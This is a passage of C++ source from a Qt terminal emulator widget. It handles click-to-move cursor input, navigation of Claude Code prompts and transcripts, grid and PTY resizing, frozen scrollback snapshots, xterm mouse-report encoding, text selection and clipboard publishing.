        if (cursorGlobalLine >= pr.startLine && cursorGlobalLine <= pr.endLine && !pr.hasOutput) {
            inPrompt = true;
            break;
        }
    }
    if (!inPrompt) return;

    // Calculate offset from current cursor position and send arrow keys
    int clickGlobalLine = m_grid->scrollbackSize() + row;
    if (clickGlobalLine != cursorGlobalLine) return;  // Only same line

    // ANTS-6654 — one arrow moves one character, and a wide character takes
    // two columns: count the characters between, not the columns. A click on
    // a wide character's right half lands on the character.
    if (col > 0 && cellAtGlobal(clickGlobalLine, col).isWideCont) --col;
    int delta = 0;
    for (int c = std::min(col, cursorCol); c < std::max(col, cursorCol); ++c)
        if (!cellAtGlobal(clickGlobalLine, c).isWideCont) ++delta;
    if (col < cursorCol) delta = -delta;
    if (delta == 0) return;

    QByteArray arrows;
    // ANTS-1666 — honour DECCKM (application cursor keys). zsh vi-mode and
    // readline put the cursor keys in application mode (ESC O x); emitting the
    // normal-mode form (ESC [ x) there makes click-to-move land on the wrong
    // column. Same forms as encodeLegacyKey's arrow keys.
    const bool appCursor = m_grid->applicationCursorKeys();
    const char *arrow = (delta > 0) ? (appCursor ? "\x1BOC" : "\x1B[C")
                                    : (appCursor ? "\x1BOD" : "\x1B[D");
    // The click is on the cursor's own line, so the move is at most a pane
    // width.
    for (int i = 0; i < std::abs(delta); ++i)
        arrows += arrow;

    ptyWrite(arrows);
}

bool TerminalWidget::claudeTranscriptShown() const {
    return m_grid->altScreenActive() && m_scrollOffset == 0
        && ClaudePromptDetect::isTranscriptFooter(lineText(m_grid->scrollbackSize() + m_grid->rows() - 1));
}

// Jumps in Claude Code's full-screen view, opening its transcript first.
void TerminalWidget::navigateClaudeTranscript(int direction) {
    if (claudeTranscriptShown()) {
        ptyWrite(direction < 0 ? "{" : "}");
        return;
    }
    // The transcript opens at the last prompt, so there is no next one. A
    // second Ctrl+O before it shows would close it again.
    if (direction > 0 || !m_transcriptOpening.hasExpired()
        || foregroundProcess() != QLatin1String("claude"))
        return;
    m_transcriptOpening.setRemainingTime(3000);
    ptyWrite("\x0f");  // Ctrl+O; onVtBatch jumps once the transcript shows
}

// Whether a prompt typed to Claude Code starts on this line, in its classic
// view: it draws one as "❯ text" on a band of its own colour.
bool TerminalWidget::claudePromptAt(int globalLine) const {
    const Cell &mark = cellAtGlobal(globalLine, 0);
    return mark.codepoint == 0x276F && mark.attrs.bg.isValid()
        && !mark.attrs.bg.identical(CellColor(m_grid->defaultBg()));
}

// The nearest such prompt above `line` and below `stop`, or `stop`.
int TerminalWidget::claudePromptAbove(int line, int stop) const {
    while (--line > stop)
        if (claudePromptAt(line)) return line;
    return stop;
}

void TerminalWidget::navigatePrompt(int direction) {
    if (m_grid->altScreenActive() && m_scrollOffset == 0) {
        // A full-screen program: its prompts are not on lines of ours.
        navigateClaudeTranscript(direction);
        return;
    }
    const auto &regions = m_grid->promptRegions();
    const int scrollbackSize = m_grid->scrollbackSize();
    const int viewTop = firstVisibleGlobalLine();

    // A prompt within one line of the view's top counts as the current
    // one, so a repeat press moves past it. Bookmarks do the same.
    if (direction < 0) {
        int target = -1;
        for (int i = static_cast<int>(regions.size()) - 1; i >= 0 && target < 0; --i)
            if (regions[i].startLine < viewTop - 1) target = regions[i].startLine;
        target = claudePromptAbove(viewTop - 1, target);
        if (target < 0 && regions.empty()) return;
        scrollToGlobalLine(std::max(target, 0));  // 0: already at the topmost prompt
    } else {
        int target = scrollbackSize;  // already at the last prompt
        for (const auto &region : regions) {
            if (region.startLine > viewTop + 1) {
                target = std::min(target, region.startLine);
                break;
            }
        }
        for (int line = viewTop + 2; line < target; ++line)
            if (claudePromptAt(line)) target = line;
        if (target == scrollbackSize && regions.empty() && claudePromptAbove(viewTop + 2, -1) < 0)
            return;  // no prompt at all
        scrollToGlobalLine(target);
    }
}

// ANTS-7893 — wheel, keys and drag all step in visible lines.
void TerminalWidget::scrollByRows(int delta) {
    const auto view = currentView();
    m_scrollOffset = view.offsetAt(view.position() - delta);
}

void TerminalWidget::scrollToGlobalLine(int line) {
    stopSmoothScroll();
    const auto view = currentView();
    m_scrollOffset = view.offsetAt(view.positionOf(line));
    updateScrollBar();  // ANTS-5078 — keep the bar in step with the view
    update();
}

void TerminalWidget::forceRecalcSize() {
    recalcGridSize();
    // Always waits, even when the grid's size did not change: an earlier
    // resize may still be queued on the worker, ahead of this call.
    resizePty(m_grid->rows(), m_grid->cols(), Qt::BlockingQueuedConnection);
}

QSize TerminalWidget::gridMargins() const {
    const int scrollBarW = m_scrollBar ? m_scrollBar->width() : 0;
    const int searchBarH = searchBarHeight();
    return {m_padding * 2 + scrollBarW, m_padding * 2 + searchBarH};
}

QSize TerminalWidget::sizeForGrid(int cols, int rows) const {
    return gridMargins() + QSize(cols * m_cellWidth, rows * m_cellHeight);
}

QSize TerminalWidget::gridForSize(QSize size) const {
    const QSize avail = (size - gridMargins()).expandedTo(QSize(0, 0));
    return {avail.width() / m_cellWidth, avail.height() / m_cellHeight};
}

void TerminalWidget::resizeGrid(int rows, int cols) {
    const bool reflow = cols != m_grid->cols();
    const bool selection = m_hasSelection || m_selecting;
    std::vector<int> lines = m_bookmarks;
    if (selection) lines.insert(lines.end(), {m_selStart.line, m_selEnd.line});
    m_grid->resize(rows, cols, &lines);
    if (selection) {
        const int end = lines.back();
        lines.pop_back();
        const int start = lines.back();
        lines.pop_back();
        // A re-wrap moves the selected text to other columns, so the selection
        // goes; otherwise it stays on its lines.
        if (reflow || start < 0 || end < 0) {
            clearSelection();
            m_selecting = false;
            m_selectionScrollTimer.stop();
        } else {
            m_selStart.line = start;
            m_selEnd.line = end;
        }
    }
    std::erase_if(lines, [](int line) { return line < 0; });
    lines.erase(std::unique(lines.begin(), lines.end()), lines.end());
    m_bookmarks = std::move(lines);
}

void TerminalWidget::recalcGridSize() {
    const QSize fits = gridForSize(size());
    int cols = std::max(fits.width(), 10);
    int rows = std::max(fits.height(), 3);

    // Defer the resize when the widget isn't laid out yet. This
    // happens during restoreSessions for tabs that aren't the
    // currently-active tab: QTabWidget/QStackedWidget hasn't
    // propagated its size to hidden pages yet, so width()/height()
    // return the default-constructed (tiny) geometry. Reflowing the
    // grid to 10 cols × 3 rows inside TerminalGrid::resize()
    // re-wraps every saved line into many narrow rows that push
    // into scrollback — appearing as "scrollable blank lines above
    // the prompt" on inactive tabs after a restart (user report
    // 2026-04-18). The widget's own resizeEvent will fire naturally
    // once QTabWidget lays it out (either at activation time or
    // when the main window finishes laying out), and recalcGridSize
    // will run again with real dimensions.
    //
    // Threshold: the widget is under 20 px in both directions and the
    // computed size differs from the grid's current one. Genuinely
    // tiny-but-laid-out windows (rare) still fall through to the resize
    // below.
    const bool preLayout = (width() < 20 && height() < 20);
    if (preLayout && (rows != m_grid->rows() || cols != m_grid->cols())) {
        // Skip — the real resize will come via resizeEvent later.
        return;
    }

    if (cols != m_grid->cols() || rows != m_grid->rows()) {
        // ANTS-5078 — a width change reflows scrollback. Two of them before the
        // next slice can restore cols(), which the exporter's own check misses.
        if (m_exporter && cols != m_grid->cols())
            finishExport(false, tr("the terminal was resized"));
        resizeGrid(rows, cols);
        resizePty(rows, cols, Qt::QueuedConnection);
        // Invalidate the frozen-view snapshot: its row/col dimensions
        // no longer match the live grid, and the grid's reflow may
        // have moved content between screen and scrollback in ways the
        // snapshot doesn't track. Clearing here lets updateScrollBar
        // below re-capture at the new dimensions if the user is still
        // scrolled up.
        clearScreenSnapshot();
        // ANTS-1199 — if a sync-output (DEC mode 2026 BSU) block is
        // active when the grid resizes, re-capture immediately at the
        // new dimensions. The next-batch disjunction in `onVtBatch`
        // also recovers, but until that batch arrives (could be
        // hundreds of milliseconds during human-paced output) the
        // user sees the live mid-applied frame the BSU was supposed
        // to hide. Spec ANTS-1148 §H1 calls out this exact gap.
        if (m_syncOutputActive) {
            captureScreenSnapshot();
        }
        if (m_searchRe) performSearch();  // the matches hold old line numbers
    } else if (ptyPixelsFor(rows, cols) != m_ptyPixels) {
        resizePty(rows, cols, Qt::QueuedConnection);  // ANTS-7203 — same cells, new font size
    }
    positionScrollBar();
    updateScrollBar();
}

QSize TerminalWidget::ptyPixelsFor(int rows, int cols) const {
    // winsize holds unsigned shorts.
    const qreal dpr = devicePixelRatioF();
    const auto px = [](qreal v) { return std::clamp(qRound(v), 0, 0xFFFF); };
    return {px(cols * m_cellWidth * dpr), px(rows * m_cellHeight * dpr)};
}

void TerminalWidget::resizePty(int rows, int cols, Qt::ConnectionType wait) {
    if (!m_vtStream) return;
    m_ptyPixels = ptyPixelsFor(rows, cols);
    QMetaObject::invokeMethod(m_vtStream, "resize", wait,
                              Q_ARG(int, rows), Q_ARG(int, cols),
                              Q_ARG(int, m_ptyPixels.width()),
                              Q_ARG(int, m_ptyPixels.height()));
}

void TerminalWidget::positionScrollBar() {
    if (!m_scrollBar) return;
    int sbW = m_scrollBar->sizeHint().width();
    const int searchBarH = searchBarHeight();
    m_scrollBar->setGeometry(width() - sbW, searchBarH, sbW, height() - searchBarH);
}

void TerminalWidget::updateScrollBar() {
    if (!m_scrollBar) return;
    // ANTS-7893 — normalise after output, eviction or resize. Counting
    // visible lines keeps the thumb moving steadily across long folds.
    const auto view = currentView();
    const int maxScroll = view.maximum();
    m_scrollOffset = view.offsetAt(view.position());

    // 0.6.33 — frozen-view snapshot (user spec 2026-04-18: "I wanted
    // the ability to be able to scrollback and read previously provided
    // information while Claude Code was adding to the viewport at the
    // bottom"). When the user scrolls up, capture the screen rows into
    // a side snapshot; while scrolled up, cellAtGlobal() reads from
    // the snapshot instead of the live screen. The viewport's content
    // is therefore completely immune to any program's screen writes —
    // including the partial-overlap zone where the viewport includes
    // the top of the screen. When the user returns to the bottom
    // (m_scrollOffset == 0) the snapshot is cleared and the live
    // screen resumes rendering. Every transition routes through
    // updateScrollBar(), so one place catches wheel/scrollbar/
    // keyboard/anchor/clear paths.
    // ANTS-1148 — disjunction matches the spec's unified-predicate
    // pattern. Pre-1148 this site only considered scroll-up; if the
    // user scrolled back to bottom while sync was still active, the
    // snapshot would be cleared and the next paint would read the
    // live half-applied grid (transition row 7 in the spec table).
    const bool wantFrozen = (m_scrollOffset > 0) || m_syncOutputActive;
    const bool haveFrozen = !m_frozenScreenRows.empty();
    if (wantFrozen && !haveFrozen) captureScreenSnapshot();
    else if (!wantFrozen && haveFrozen) clearScreenSnapshot();
    // Block signals to avoid re-entrant valueChanged -> scrollOffset update
    m_scrollBar->blockSignals(true);
    m_scrollBar->setMaximum(maxScroll);
    m_scrollBar->setPageStep(m_grid->rows());
    m_scrollBar->setValue(view.position());
    m_scrollBar->blockSignals(false);
    // Show scrollbar only when there's scrollback
    m_scrollBar->setVisible(maxScroll > 0);
    updateScrollToBottomButton();
}

TerminalWidget::CellPos TerminalWidget::pixelToCell(const QPoint &pos) const {
    int col = std::clamp((pos.x() - m_padding) / m_cellWidth, 0, m_grid->cols() - 1);
    int vr = std::clamp((pos.y() - gridTop()) / m_cellHeight, 0, m_grid->rows() - 1);
    const auto view = currentView();
    if (m_selecting && vr >= view.count())
        return {view.lineAt(view.count() - 1), m_grid->cols() - 1};
    return {view.lineAt(vr), col};
}

TerminalWidget::GlobalRow TerminalWidget::globalRow(int globalLine) const {
    GlobalRow row;
    const int scrollbackSize = m_grid->scrollbackSize();
    if (globalLine >= 0 && globalLine < scrollbackSize) {
        row.cells = &m_grid->scrollbackLine(globalLine);
        row.width = static_cast<int>(row.cells->size());
        row.marks = &m_grid->scrollbackCombining(globalLine);
        return row;
    }
    const int sr = globalLine - scrollbackSize;
    if (sr < 0 || sr >= m_grid->rows()) return row;
    row.width = m_grid->cols();
    // Frozen-view snapshot: while the user is scrolled up, the screen
    // portion of the viewport reads from the snapshot taken at scroll-up
    // time, not the live screen. That makes the user's view fully immune
    // to incoming PTY output. When m_scrollOffset returns to 0, the
    // snapshot is cleared (see updateScrollBar) and live reads resume.
    // ANTS-8026 — each line pushed since then moved the rows below it one up:
    // without the shift the view repeated a line per push. At the bottom only
    // a paused display holds the snapshot, and it shows it as captured.
    const std::vector<Cell> &live = m_grid->screenRowCells(sr);
    const std::size_t frozenRow = frozenRowFor(sr);
    if (frozenRow < m_frozenScreenRows.size()) {
        row.cells = &m_frozenScreenRows[frozenRow];
        row.liveCells = &live;
        row.marks = &m_frozenScreenCombining[frozenRow];
    } else {
        row.cells = &live;
        row.marks = &m_grid->screenCombining(sr);
    }
    return row;
}

const Cell &TerminalWidget::GlobalRow::cell(int col) const {
    static const Cell s_blankCell{' ', {}};
    if (col < 0 || col >= width) return s_blankCell;
    if (col < static_cast<int>(cells->size())) return (*cells)[col];
    if (liveCells && col < static_cast<int>(liveCells->size())) return (*liveCells)[col];
    return s_blankCell;
}

const std::vector<uint32_t> *TerminalWidget::GlobalRow::combining(int col) const {
    if (!marks) return nullptr;
    const auto it = marks->find(col);
    return it == marks->end() ? nullptr : &it->second;
}

int TerminalWidget::GlobalRow::composedUnits(int col) const {
    const Cell &c = cell(col);
    if (c.isWideCont) return 0;
    int n = Utf16::units(scalarOrReplacement(c.codepoint == 0 ? ' ' : c.codepoint));
    if (const auto *comb = combining(col))
        for (uint32_t combCp : *comb) n += Utf16::units(scalarOrReplacement(combCp));
    return n;
}

const Cell &TerminalWidget::cellAtGlobal(int globalLine, int col) const {
    return globalRow(globalLine).cell(col);
}

std::size_t TerminalWidget::frozenRowFor(int screenRow) const {
    return static_cast<std::size_t>(screenRow)
        + (m_scrollOffset > 0 ? m_grid->scrollbackPushed() - m_frozenPushed : 0);
}

void TerminalWidget::captureScreenSnapshot() {
    const int rows = m_grid->rows();
    const int cols = m_grid->cols();
    m_frozenScreenRows.clear();
    m_frozenScreenRows.reserve(rows);
    m_frozenScreenCombining.clear();
    m_frozenScreenCombining.reserve(rows);
    m_frozenScreenHyperlinks.clear();
    m_frozenScreenHyperlinks.reserve(rows);
    for (int r = 0; r < rows; ++r) {
        std::vector<Cell> row;
        row.reserve(cols);
        for (int c = 0; c < cols; ++c)
            row.push_back(m_grid->cellAt(r, c));
        m_frozenScreenRows.push_back(std::move(row));
        m_frozenScreenCombining.push_back(m_grid->screenCombining(r));
        m_frozenScreenHyperlinks.push_back(m_grid->screenHyperlinks(r));
    }
    // ANTS-1148 — snapshot the cursor position too. Pre-1148 the
    // snapshot was scrolled-up-only and the cursor was always
    // hidden via the m_scrollOffset==0 gate at paintEvent. Post-
    // 1148 the snapshot also covers BSU-from-bottom where the
    // cursor IS rendered; effectiveCursorRow/Col() route reads
    // from these members when the snapshot is populated.
    m_frozenCursorRow = m_grid->cursorRow();
    m_frozenCursorCol = m_grid->cursorCol();
    m_frozenPushed = m_grid->scrollbackPushed();
}

void TerminalWidget::clearScreenSnapshot() {
    m_frozenScreenRows.clear();
    m_frozenScreenCombining.clear();
    m_frozenScreenHyperlinks.clear();
    m_frozenCursorRow = 0;
    m_frozenCursorCol = 0;
}

const std::vector<uint32_t> *TerminalWidget::combiningAt(int globalLine, int col) const {
    return globalRow(globalLine).combining(col);
}

QString TerminalWidget::cellText(int globalLine, int col) const {
    const Cell &c = cellAtGlobal(globalLine, col);
    if (c.codepoint == ' ' || c.codepoint == 0) return {};
    uint32_t cp = c.codepoint;
    QString text = QString::fromUcs4(reinterpret_cast<const char32_t *>(&cp), 1);
    if (auto *comb = combiningAt(globalLine, col)) {
        for (uint32_t combCp : *comb)
            text += QString::fromUcs4(reinterpret_cast<const char32_t *>(&combCp), 1);
    }
    return text;
}

bool TerminalWidget::mouseReportingActive() const {
    return m_grid->mouseButtonMode() || m_grid->mouseMotionMode() || m_grid->mouseAnyMode();
}

// ANTS-1752 — single SGR/X10 mouse-report encoder. Shared by
// sendMouseEvent (clicks / drags / motion) and wheelEvent (wheel
// buttons 64-67). `button` is the base xterm button code;
// encodeMouseReport adds the modifier and motion bits and applies the X10
// 223-clamp.
void TerminalWidget::emitMouseReport(int button, int col, int row,
                                     int mods, bool press, bool release) {
    if (!hasPty()) return;
    if (row < 1 || row > m_grid->rows()) return;
    ptyWrite(encodeMouseReport(button, col, row, mods, press, release,
                               m_grid->mouseSgrMode()),
             /*isInput=*/false);
}

QByteArray TerminalWidget::encodeMouseReport(int button, int col, int row, int mods,
                                             bool press, bool release, bool sgr) {
    // Motion events set the +32 motion bit. The no-button motion case
    // already carries it via button==35 (3 + 32); only a button-held drag
    // (button 0/1/2) needs the flag added. ANTS-1664 — pre-fix this
    // unconditionally added +32, so SGR-any-mode reported 67 instead of 35
    // for no-button motion. ANTS-6654 — the normal encoding needs it too.
    const int motion = (!press && !release && button < 32) ? 32 : 0;
    if (sgr) {
        // SGR mode: CSI < button;col;row M/m
        const char suffix = release ? 'm' : 'M';
        return QString("\x1B[<%1;%2;%3%4").arg(button + mods + motion).arg(col)
            .arg(row).arg(suffix).toUtf8();
    }
    // Normal mode (1000/1002/1003): CSI M Cb Cx Cy (all + 32). 0.7.53 — clamp
    // col/row at 223 so col+32 stays <= 255; otherwise a byte ≥ 0xE0 looks
    // like a UTF-8 lead and the apps reading the emit stream mis-frame
    // subsequent bytes as continuations. ANTS-6654 — a release is reported
    // as button 3, as xterm does; only X10 mode 9, which Ants does not
    // offer, leaves releases out.
    const int cbButton = release ? 3 : button + motion;
    QByteArray seq("\x1B[M");
    seq.append(static_cast<char>(cbButton + mods + 32));
    seq.append(static_cast<char>(std::min(col, 223) + 32));
    seq.append(static_cast<char>(std::min(row, 223) + 32));
    return seq;
}

int TerminalWidget::takeWheelNotches(int &accum, int delta) {
    accum += delta;
    const int notches = accum / 120;  // truncates toward zero, either sign
    accum -= notches * 120;
    return notches;
}

int TerminalWidget::mouseReportButton(Qt::MouseButton button, Qt::MouseButtons held,
                                      bool press, bool release) {
    // ANTS-6654 — a press or release names its own button; Back, Forward and
    // the other extra buttons have no report code here, so they send none.
    if (press || release) {
        switch (button) {
        case Qt::LeftButton:   return 0;
        case Qt::MiddleButton: return 1;
        case Qt::RightButton:  return 2;
        default:               return -1;
        }
    }
    if (held & Qt::LeftButton)   return 0;
    if (held & Qt::MiddleButton) return 1;
    if (held & Qt::RightButton)  return 2;
    return 35;  // motion with no button
}

void TerminalWidget::sendMouseEvent(QMouseEvent *event, bool press, bool release) {
    if (!hasPty()) return;
    CellPos cell = pixelToCell(event->pos());
    int col = cell.col + 1; // 1-based
    int row = cell.line - m_grid->scrollbackSize() + 1; // 1-based screen row
    if (row < 1 || row > m_grid->rows()) return;

    const int button = mouseReportButton(event->button(), event->buttons(), press, release);
    if (button < 0) return;

    // Add modifier bits
    int mods = 0;
    if (event->modifiers() & Qt::ShiftModifier) mods |= 4;
    if (event->modifiers() & Qt::AltModifier) mods |= 8;
    if (event->modifiers() & Qt::ControlModifier) mods |= 16;

    emitMouseReport(button, col, row, mods, press, release);
}

void TerminalWidget::mousePressEvent(QMouseEvent *event) {
    // Mouse reporting to application (unless Shift held for override)
    if (mouseReportingActive() && !(event->modifiers() & Qt::ShiftModifier)) {
        sendMouseEvent(event, true, false);
        return;
    }

    if (event->button() == Qt::LeftButton) {
        // Exit URL quick-select mode on any click
        if (m_urlQuickSelectActive) {
            exitUrlQuickSelect();
            return;
        }

        const CellPos cell = pixelToCell(event->pos());
        if (cell.line < 0) {   // the spare rows a fold leaves at the bottom
            clearSelection();
            update();
            return;
        }

        // Ctrl+Click opens URLs and file paths
        if (event->modifiers() & Qt::ControlModifier) {
            const auto &spans = urlSpansForLine(cell.line);
            for (const auto &s : spans) {
                if (cell.col >= s.startCol && cell.col <= s.endCol) {
                    openUrlSpan(s);
                    return;
                }
            }
            if (const auto reference = referenceAtCell(cell)) {
                emit referenceActivated(*reference);
                return;
            }
        }
        // Alt+Click: rectangular selection mode start OR semantic output select
        if (event->modifiers() & Qt::AltModifier) {
            if (event->modifiers() & Qt::ShiftModifier) {
                // Alt+Shift+Click: semantic output selection
                selectCommandOutput(cell.line);
                return;
            }
            // Alt+drag starts rectangular/column selection
            m_rectSelection = true;
            clearSelection();
            m_selecting = true;
            m_selStart = cell;
            m_selEnd = m_selStart;
            update();
            return;
        }

        // Click on fold triangle to toggle fold
        if (event->pos().x() < m_padding + 10) {
            const auto &regions = m_grid->promptRegions();
            auto it = std::lower_bound(regions.begin(), regions.end(), cell.line,
                [](const PromptRegion &pr, int line) { return pr.startLine < line; });
            for (; it != regions.end() && it->startLine == cell.line; ++it) {
                const auto i = static_cast<std::size_t>(it - regions.begin());
                if (canFold(regions, i)) {
                    toggleFoldAt(static_cast<int>(i));
                    return;
                }
            }
        }

        // Triple-click detection: select entire line
        if (m_lastClickTime.elapsed() < 400 && cell.line == m_lastClickCell.line) {
            m_clickCount++;
        } else {
            m_clickCount = 1;
        }
        m_lastClickTime.restart();
        m_lastClickCell = cell;

        if (m_clickCount >= 3) {
            // Triple-click: select entire line
            int globalLine = cell.line;
            // ANTS-1841 — declare LINEAR selection mode. This branch
            // returns before the fall-through `m_rectSelection = false`
            // below, so an Alt-drag (which sets m_rectSelection) followed
            // by a triple-click on the same cell would otherwise leave
            // the flag set and run this full-line selection under
            // rect-selection semantics.
            m_rectSelection = false;
            m_selStart = CellPos{globalLine, 0};
            m_selEnd = CellPos{globalLine, m_grid->cols() - 1};
            m_hasSelection = true;
            m_selecting = false;
            m_clickCount = 0;

            publishSelection();
            update();
            return;
        }

        m_rectSelection = false;
        clearSelection();
        m_selecting = true;
        m_selStart = cell;
        m_selEnd = m_selStart;
        update();
    }
    if (event->button() == Qt::MiddleButton)
        pasteFromClipboard(QClipboard::Selection);
}

void TerminalWidget::mouseMoveEvent(QMouseEvent *event) {
    // Mouse motion reporting. A selection started with Shift keeps the mouse
    // until its button is up, though Shift is let go first.
    if (mouseReportingActive() && !(event->modifiers() & Qt::ShiftModifier) && !m_selecting) {
        bool anyButton = event->buttons() != Qt::NoButton;
        if (m_grid->mouseAnyMode() || (m_grid->mouseMotionMode() && anyButton)) {
            CellPos cell = pixelToCell(event->pos());
            if (cell != m_lastMouseCell) {
                m_lastMouseCell = cell;
                sendMouseEvent(event, false, false);
            }
        }
        // ANTS-6853 — links are not clickable while the program takes the
        // mouse, so a hand left from an earlier hover goes back to the resting
        // pointer.
        setCursor(restingCursor());
        return;
    }

    if (m_selecting) {
        m_lastMousePos = event->pos();
        m_selEnd = pixelToCell(event->pos());
        m_hasSelection = (m_selStart != m_selEnd);

        // Auto-scroll when dragging past top/bottom edges
        if (event->pos().y() < gridTop()) {
            m_selectionScrollDirection = 1; // scroll up (increase offset)
            if (!m_selectionScrollTimer.isActive())
                m_selectionScrollTimer.start();
        } else if (event->pos().y() > height() - m_padding) {
            m_selectionScrollDirection = -1; // scroll down (decrease offset)
            if (!m_selectionScrollTimer.isActive())
                m_selectionScrollTimer.start();
        } else {
            m_selectionScrollDirection = 0;
            m_selectionScrollTimer.stop();
        }

        update();
    }

    // URL hover detection — underline on hover, show hand cursor
    CellPos cell = pixelToCell(event->pos());
    int oldHoverLine = m_hoverGlobalLine;
    int oldHoverCol = m_hoverCol;
    m_hoverGlobalLine = -1;
    m_hoverCol = -1;

    const auto &spans = urlSpansForLine(cell.line);
    bool onLink = false;
    for (const auto &s : spans) {
        if (cell.col >= s.startCol && cell.col <= s.endCol) {
            onLink = true;
            m_hoverGlobalLine = cell.line;
            m_hoverCol = cell.col;
            break;
        }
    }
    // ANTS-7882 — a hash or an id is not underlined, as it may name nothing;
    // the hand shows it can be opened while Ctrl is held.
    if (!onLink && (event->modifiers() & Qt::ControlModifier))
        onLink = referenceAtCell(cell).has_value();
    setCursor(onLink ? Qt::PointingHandCursor : restingCursor());

    // Repaint if hover state changed
    if (m_hoverGlobalLine != oldHoverLine || m_hoverCol != oldHoverCol)
        update();
}

// ANTS-7239 — the pointer away from a link: the shape the program set with
// OSC 22, else the I-beam.
Qt::CursorShape TerminalWidget::restingCursor() const {
    return m_grid->pointerShape().value_or(Qt::IBeamCursor);
}

void TerminalWidget::mouseReleaseEvent(QMouseEvent *event) {
    const bool endsSelection = event->button() == Qt::LeftButton && m_selecting;
    if (mouseReportingActive() && !(event->modifiers() & Qt::ShiftModifier) && !endsSelection) {
        sendMouseEvent(event, false, true);
        return;
    }

    if (endsSelection) {
        m_selEnd = pixelToCell(event->pos());
        m_selecting = false;
        m_selectionScrollTimer.stop();
        m_selectionScrollDirection = 0;
        m_hasSelection = (m_selStart != m_selEnd);
        if (m_hasSelection) {
            publishSelection();
        } else {
            // Simple click (no drag) — click-to-move cursor in prompt
            CellPos cell = pixelToCell(event->pos());
            clickToMoveCursor(cell.col, cell.line - m_grid->scrollbackSize());
        }
        update();
    }
}

void TerminalWidget::mouseDoubleClickEvent(QMouseEvent *event) {
    // ANTS-6532 — Qt delivers a double-click's second press here, not to
    // mousePressEvent; while the app reports the mouse, the press is its.
    if (mouseReportingActive() && !(event->modifiers() & Qt::ShiftModifier)) {
        sendMouseEvent(event, true, false);
        return;
    }
    if (event->button() == Qt::LeftButton) {
        CellPos cell = pixelToCell(event->pos());
        int globalLine = cell.line;
        if (globalLine < 0) return;
        int col = cell.col;
        // ANTS-7253 — this event is the second press: count it, so the
        // next press in mousePressEvent is the third of a triple-click.
        m_clickCount = 2;
        m_lastClickTime.restart();
        m_lastClickCell = cell;

        // A wide character's second cell holds codepoint 0 but belongs to
        // the character, so it is part of the word (ANTS-7241).
        auto isWordCell = [&](int c) {
            const Cell &here = cellAtGlobal(globalLine, c);
            if (here.isWideCont) return true;
            const uint32_t cp = here.codepoint;
            return cp != ' ' && cp != 0 && cp != '\t';
        };

        if (!isWordCell(col)) return;

        int left = col;
        while (left > 0 && isWordCell(left - 1))
            --left;
        int right = col;
        while (right < m_grid->cols() - 1 && isWordCell(right + 1))
            ++right;

        m_selStart = CellPos{globalLine, left};
        m_selEnd = CellPos{globalLine, right};
        m_hasSelection = true;
        m_selecting = false;

        publishSelection();
        update();
    } else {
        mousePressEvent(event);  // a second middle-click pastes again
    }
}

bool TerminalWidget::hasSelection() const {
    return m_hasSelection;
}

void TerminalWidget::clearSelection() {
    m_hasSelection = false;
    m_selStart = CellPos{-1, -1};
    m_selEnd = CellPos{-1, -1};
    m_selTextCache = {};   // ANTS-5791 — release the text
}

TerminalWidget::OrderedSelection TerminalWidget::orderedSelection() const {
    CellPos s = m_selStart, e = m_selEnd;
    if (s.line > e.line || (s.line == e.line && s.col > e.col))
        std::swap(s, e);
    OrderedSelection sel;
    sel.startLine = s.line;
    sel.startCol = s.col;
    sel.endLine = e.line;
    sel.endCol = e.col;
    sel.rectColMin = std::min(m_selStart.col, m_selEnd.col);
    sel.rectColMax = std::max(m_selStart.col, m_selEnd.col);
    sel.rect = m_rectSelection;
    return sel;
}

void TerminalWidget::publishSelection() {
    const QString text = selectedText();
    if (text.isEmpty()) return;
    clipboardguard::writeText(text, clipboardguard::Source::Trusted,
                              QClipboard::Selection);
    if (m_autoCopyOnSelect)
        clipboardguard::writeText(text, clipboardguard::Source::Trusted);
}

QString TerminalWidget::selectedText() const {
    if (!m_hasSelection) return {};
    SelectionTextCache &c = m_selTextCache;
    const uint64_t revision = m_grid->contentRevision();
    if (c.valid && c.revision == revision && c.start == m_selStart &&
        c.end == m_selEnd && c.rect == m_rectSelection)
        return c.text;
    c.text     = selectedText(-1, nullptr);
    c.revision = revision;
    c.start    = m_selStart;
    c.end      = m_selEnd;
    c.rect     = m_rectSelection;
    c.valid    = true;
    return c.text;
}

// ANTS-5623 — maxChars >= 0 keeps the selection's tail and builds only
// enough lines to hold that many characters (assembleSelectionTail), so a
// selection over the whole scrollback does not stall the GUI thread.
QString TerminalWidget::selectedText(qsizetype maxChars, int *linesSkipped,
                                     bool joinWrapped) const {
    // Marks a row to join; no cell holds a control character.
    const QChar kJoin(0x01);
    if (linesSkipped) *linesSkipped = 0;
    if (!m_hasSelection) return {};

    const OrderedSelection sel = orderedSelection();
    const int cols = m_grid->cols();

    auto lineAt = [&](int gl) {
        const auto [startCol, endCol] = sel.colsOn(gl, cols);
        QString line = composeCols(gl, startCol, endCol + 1);
        if (joinWrapped && !sel.rect && gl < sel.endLine && rowWrapped(gl))
            return line + kJoin;   // its trailing spaces are part of the line
        chopTrailingSpaces(line);
        return line;
    };

    const SelectionTail tail =
        assembleSelectionTail(sel.startLine, sel.endLine, lineAt, maxChars);
    if (linesSkipped) *linesSkipped = tail.linesSkipped;
    if (!joinWrapped) return tail.text;
    QString text = tail.text;
    text.remove(QString(kJoin) + QLatin1Char('\n'));
    // A cut tail can start inside a word whose head was never built, and half
    // a secret matches no rule: drop that word.
    if (tail.linesSkipped > 0 && !sel.rect && rowWrapped(sel.startLine + tail.linesSkipped - 1)) {
        static const QRegularExpression space(QStringLiteral("\\s"));
        text.remove(0, qMax<qsizetype>(0, text.indexOf(space)));
    }
    return text;
}

bool TerminalWidget::rowWrapped(int globalLine) const {
    const int scrollbackSize = m_grid->scrollbackSize();
    return globalLine < scrollbackSize ? m_grid->scrollbackLineWrapped(globalLine)
                                       : m_grid->screenLineWrapped(globalLine - scrollbackSize);
}

// --- Accessibility (ANTS-1078) ---
// See docs/specs/ANTS-1078-screen-reader-accessibility.md. const helpers read m_grid / cellAtGlobal /
// combiningAt / effectiveCursorRow()/Col() directly (grid() is non-const).

int TerminalWidget::firstVisibleGlobalLine() const {
    return currentView().lineAt(0);
}

// Last column of `globalLine` that is not a blank cell — blank ==
// codepoint 0/' ' with no combining marks (§2.6) — or -1 if all blank.
int TerminalWidget::a11yLastNonBlankCol(int globalLine) const {
    const GlobalRow row = globalRow(globalLine);
    for (int c = m_grid->cols() - 1; c >= 0; --c) {
        const Cell &cell = row.cell(c);
        const bool blankCp = (cell.codepoint == 0 || cell.codepoint == ' ');
        const auto *comb = row.combining(c);
        if (!blankCp || (comb && !comb->empty())) return c;
    }
    return -1;
}

